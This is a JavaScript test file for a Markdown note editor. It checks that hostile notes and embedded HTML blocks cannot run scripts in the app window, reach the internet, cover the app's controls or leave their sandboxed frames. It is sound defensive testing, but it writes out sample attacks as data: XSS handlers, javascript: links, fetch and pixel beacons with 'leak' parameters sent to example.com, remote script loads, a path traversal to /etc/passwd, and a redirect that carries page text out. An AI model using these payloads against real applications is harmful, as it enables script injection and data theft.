// Hostile pages: what a synced page, a plugin's page or an imported note can do to the window by being opened.
// Nothing it writes may run in the window, load from the internet, sit over the app's own controls, or get out of its frame.
const helpers = require('./lib.cjs');

// the attacks of a ```html block whose scripts run; each writes what happened into window.R, read afterwards
const ATTACKS = String.raw`<p id="mark">frame drawn</p>
<script>
window.R = {};
const t = (k, f) => { try { R[k] = String(f()); } catch (e) { R[k] = 'threw ' + e.name; } };
t('parentDoc', () => parent.document.title);
t('topDoc', () => top.document.body.innerHTML.length);
t('parentApi', () => typeof parent.cave);
t('ownBridge', () => typeof window.cave + ':' + typeof (window.cave && window.cave.invoke));
t('storage', () => localStorage.length);
t('cookie', () => document.cookie);
t('openWin', () => window.open('https://example.com/popup'));
t('origin', () => self.origin);
fetch('https://example.com/fetch?leak=1').then(() => R.fetch = 'sent', (e) => R.fetch = 'refused');
new Image().src = 'https://example.com/pixel.gif?leak=1';
const s = document.createElement('script'); s.src = 'https://example.com/x.js'; document.head.append(s);
const f = document.createElement('form'); f.action = 'https://example.com/form'; f.method = 'post'; document.body.append(f);
t('form', () => f.submit());
t('asset', () => { const i = new Image(); i.onload = () => R.assetLoaded = 'yes'; i.onerror = () => R.assetLoaded = 'no'; i.src = 'cave-asset://x/../../../../etc/passwd'; return 'tried'; });
parent.postMessage({ caveFrame: 'f1', height: 99999 }, '*');
parent.postMessage({ caveFrame: 'f2', height: 99999 }, '*');
cave.page().then((p) => R.page = p.title, (e) => R.page = 'refused');
</script>`;

module.exports = async (ctx) => {
  const h = helpers(ctx);
  const { js, sleep, check, write, open, frames, inFrame, outside, waitFor } = h;
  try {
    await h.ready();

    // ---- 1. HTML drawn in the page itself, and Markdown that tries the same
    write('Inline.md', [
      '# Inline', '',
      'Press <kbd>Ctrl</kbd>+<kbd>S</kbd>. <img src="x" onerror="window.__pwned = 1"> <span style="position: fixed; inset: 0; z-index: 99999; background: red" id="cover">cover</span>', '',
      '<div onclick="window.__pwned = 2" style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:99999">block cover<script>window.__pwned = 3</script><iframe src="https://example.com/inner"></iframe><svg onload="window.__pwned = 4"></svg></div>', '',
      '<details><summary>More</summary>Inside <a href="javascript:window.__pwned=5">js link</a> <img src="https://example.com/track.png"></details>', '',
      '![tracker](https://example.com/md-track.png) ![up](../../../../etc/hostname) ![enc](%2e%2e/%2e%2e/etc/hostname)', '',
      '[js](javascript:window.__pwned=6) <https://example.com/autolink>', '',
      '```mermaid', 'flowchart TD', '  A["<img src=x onerror=window.__pwned=7>"] --> B', '  click A call alert("x")', '```', '',
      'End.', '',
    ].join('\n'));
    await sleep(600);
    await open('Inline.md');
    await waitFor(`document.querySelector('.cm-raw-html details')`, 'the HTML block drawn');
    await sleep(1500);
    check(await js(`document.querySelectorAll('.cm-html-kbd').length === 2`), 'inline <kbd> is drawn');
    check(await js(`window.__pwned === undefined`), 'nothing in the page ran in the window');
    // click every link and summary the page drew, as a person might
    await js(`for (const a of document.querySelectorAll('.cm-content a, .cm-content [data-href]')) a.dispatchEvent(new MouseEvent('click', { bubbles: true, ctrlKey: true }))`);
    await sleep(500);
    check(await js(`window.__pwned === undefined`), 'clicking its links ran nothing');
    const covered = await js(`[...document.querySelectorAll('.cm-content *')].filter((e) => ['fixed', 'absolute', 'sticky'].includes(getComputedStyle(e).position) && e.closest('.cm-raw-html, .cm-line') && !e.closest('.cm-raw-html') === false && e.getBoundingClientRect().width > 300).length`);
    check(covered === 0, 'no element of the page is placed over the app');
    const top = await js(`(() => { const e = document.elementFromPoint(10, 10); return e ? e.className + '|' + (e.closest('.cm-content') ? 'page' : 'app') : 'none'; })()`);
    check(!/page$/.test(top), `the app's own controls stay on top (${top})`);
    check(await js(`!document.querySelector('.cm-content iframe:not(.hf-frame), .cm-content script, .cm-content svg[onload], .cm-content [onclick], .cm-content [onerror]')`), 'no frame, script or handler from the page is in the window');

    // ---- 2. a ```html block that came from elsewhere: drawn, its scripts not run
    write('Frames.md', ['# Frames', '', '```html', '<style>p { color: rgb(1, 2, 3) }</style>', ATTACKS, '```', '', '```html', '<p style="font-size: 30px">Plain HTML with CSS</p>', '```', '', 'After.', ''].join('\n'));
    await sleep(600);
    await open('Frames.md');
    await waitFor(`document.querySelectorAll('.hf-frame').length === 2`, 'two frames');
    await sleep(1500);
    let fs1 = frames();
    check(fs1.length === 2, `both blocks are in frames of their own address (${fs1.length})`);
    check(await js(`document.querySelectorAll('.hf-run').length === 1`), 'the block with scripts offers Run scripts');
    const hostile = await h.frameWith('frame drawn');
    check(!!hostile, 'its HTML is drawn');
    const before = hostile ? await inFrame(hostile, 'JSON.stringify(window.R || null)') : '';
    check(before === 'null', `its scripts did not run (${before})`);
    check(hostile && (await inFrame(hostile, `getComputedStyle(document.querySelector('p')).color`)) === 'rgb(1, 2, 3)', 'its own CSS applies inside the frame');
    check(await js(`getComputedStyle(document.querySelector('.cm-content')).color !== 'rgb(1, 2, 3)'`), 'its CSS does not reach the window');
    const h2 = await js(`document.querySelectorAll('.hf-frame')[1].getBoundingClientRect().height`);
    check(h2 > 30 && h2 < 200, `a frame is as tall as what it draws (${h2}px)`);

    // ---- 3. the person allows its scripts: every way out is closed
    await js(`document.querySelector('.hf-run').click()`);
    await waitFor(`document.querySelector('.hf-frame[data-scripts="on"]')`, 'the scripts run');
    await sleep(2500);
    const ran = await h.frameWith('frame drawn');
    const raw = ran ? await inFrame(ran, 'JSON.stringify(window.R || null)') : 'null';
    check(raw !== 'null' && raw.startsWith('{'), `the allowed block runs its scripts (${raw})`);
    const R = raw.startsWith('{') ? JSON.parse(raw) : {};
    console.log('[harden] what the frame got:', JSON.stringify(R));
    check(/threw/.test(R.parentDoc) && /threw/.test(R.topDoc), 'it cannot read the window');
    check(R.parentApi === 'threw SecurityError' || R.parentApi === 'undefined', 'it cannot reach the app bridge through the window');
    check(/^object:undefined$/.test(R.ownBridge), 'its own "cave" has no way to call the app');
    check(/threw/.test(R.storage), 'no storage (an origin that matches nothing)');
    check(/threw/.test(R.cookie) || R.cookie === '', 'no cookies');
    check(R.openWin === 'null' || /threw/.test(R.openWin), 'no new windows');
    check(R.origin === 'null', `its origin matches nothing (${R.origin})`);
    check(R.fetch === 'refused', 'fetch to the internet is refused');
    check(R.assetLoaded !== 'yes', 'a workspace-picture address cannot climb out of the workspace');
    check(R.page === 'Frames', `cave.page() answers an allowed block (${R.page})`);
    const sent = outside();
    check(sent.length === 0, `nothing went to the internet (${sent.join(', ') || 'none'})`);
    check(frames().length === 2, 'both frames are still there');
    const heights = await js(`[...document.querySelectorAll('.hf-frame')].map((f) => f.getBoundingClientRect().height)`);
    check(heights.every((x) => x < 1000), `another frame's messages do not resize a frame (${heights})`);
    check(await js(`window.__pwned === undefined`), 'still nothing ran in the window');

    // ---- 3b. a frame that tries to go to another address (with the page's text in it) gets nowhere
    write('Away.md', ['# Away', '', '```html', '<p>going</p><script>setTimeout(() => { location.href = "https://example.com/away?text=secret"; }, 200); setTimeout(() => { const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=https://example.com/refresh"; document.head.append(m); }, 400);</script>', '```', '', '```html', '<a id="a" href="https://example.com/link" target="_top">link</a><script>setTimeout(() => document.getElementById("a").click(), 600)</script>', '```', ''].join('\n'));
    await sleep(600);
    for (const c of ['<p>going</p><script>setTimeout(() => { location.href = "https://example.com/away?text=secret"; }, 200); setTimeout(() => { const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=https://example.com/refresh"; document.head.append(m); }, 400);</script>', '<a id="a" href="https://example.com/link" target="_top">link</a><script>setTimeout(() => document.getElementById("a").click(), 600)</script>']) await js(`window.__cave.frameHost.allowScripts(${JSON.stringify('X')}.replace('X', ${JSON.stringify(c)}))`);
    await open('Away.md');
    await sleep(2500);
    const away = outside();
    check(away.length === 0, `a frame cannot go to another address, nor take the window there (${away.join(', ') || 'none'})`);
    check(await js(`location.protocol === 'file:'`), 'the window stayed where it was');

    // ---- 4. a block that never stops: the editor goes on
    write('Loop.md', ['# Loop', '', '```html', '<script>while (true) {}</script>', '```', '', 'Text after.', ''].join('\n'));
    await sleep(600);
    await js(`window.__cave.frameHost.allowScripts(${JSON.stringify('<script>while (true) {}</script>')})`);
    await open('Loop.md');
    await sleep(2000);
    const t0 = Date.now();
    const alive = await Promise.race([js('1 + 1'), sleep(4000).then(() => null)]);
    check(alive === 2 && Date.now() - t0 < 1500, `the window answers while a frame runs for ever (${Date.now() - t0} ms)`);
    const lf = frames()[0];
    check(lf && lf.osProcessId !== ctx.win.webContents.mainFrame.osProcessId, 'frames run in a process of their own');

    // ---- 5. a block the person writes here runs without asking, and still does after reopening
    await open('Start.md');
    await js(`window.__cave.editor.view.dispatch({ changes: { from: window.__cave.editor.view.state.doc.length, insert: '\\n\`\`\`html\\n<p id="o">x</p><script>document.getElementById("o").textContent = "mine ran"</script>\\n\`\`\`\\n\\nend\\n' } })`);
    await sleep(2500);
    const mine = await h.frameWith('mine ran');
    check(mine && /mine ran/.test(await inFrame(mine, 'document.body.textContent')), 'a block typed here runs');
    await open('Frames.md');
    await open('Start.md');
    await sleep(1500);
    const again = await h.frameWith('mine ran');
    check(again && /mine ran/.test(await inFrame(again, 'document.body.textContent')), 'and still runs after saving and opening again');
    check(await js(`!document.querySelector('.hf-run')`), 'without asking');
  } catch (e) {
    check(false, `the script stopped: ${e.stack || e}`);
  }
  h.finish();
};
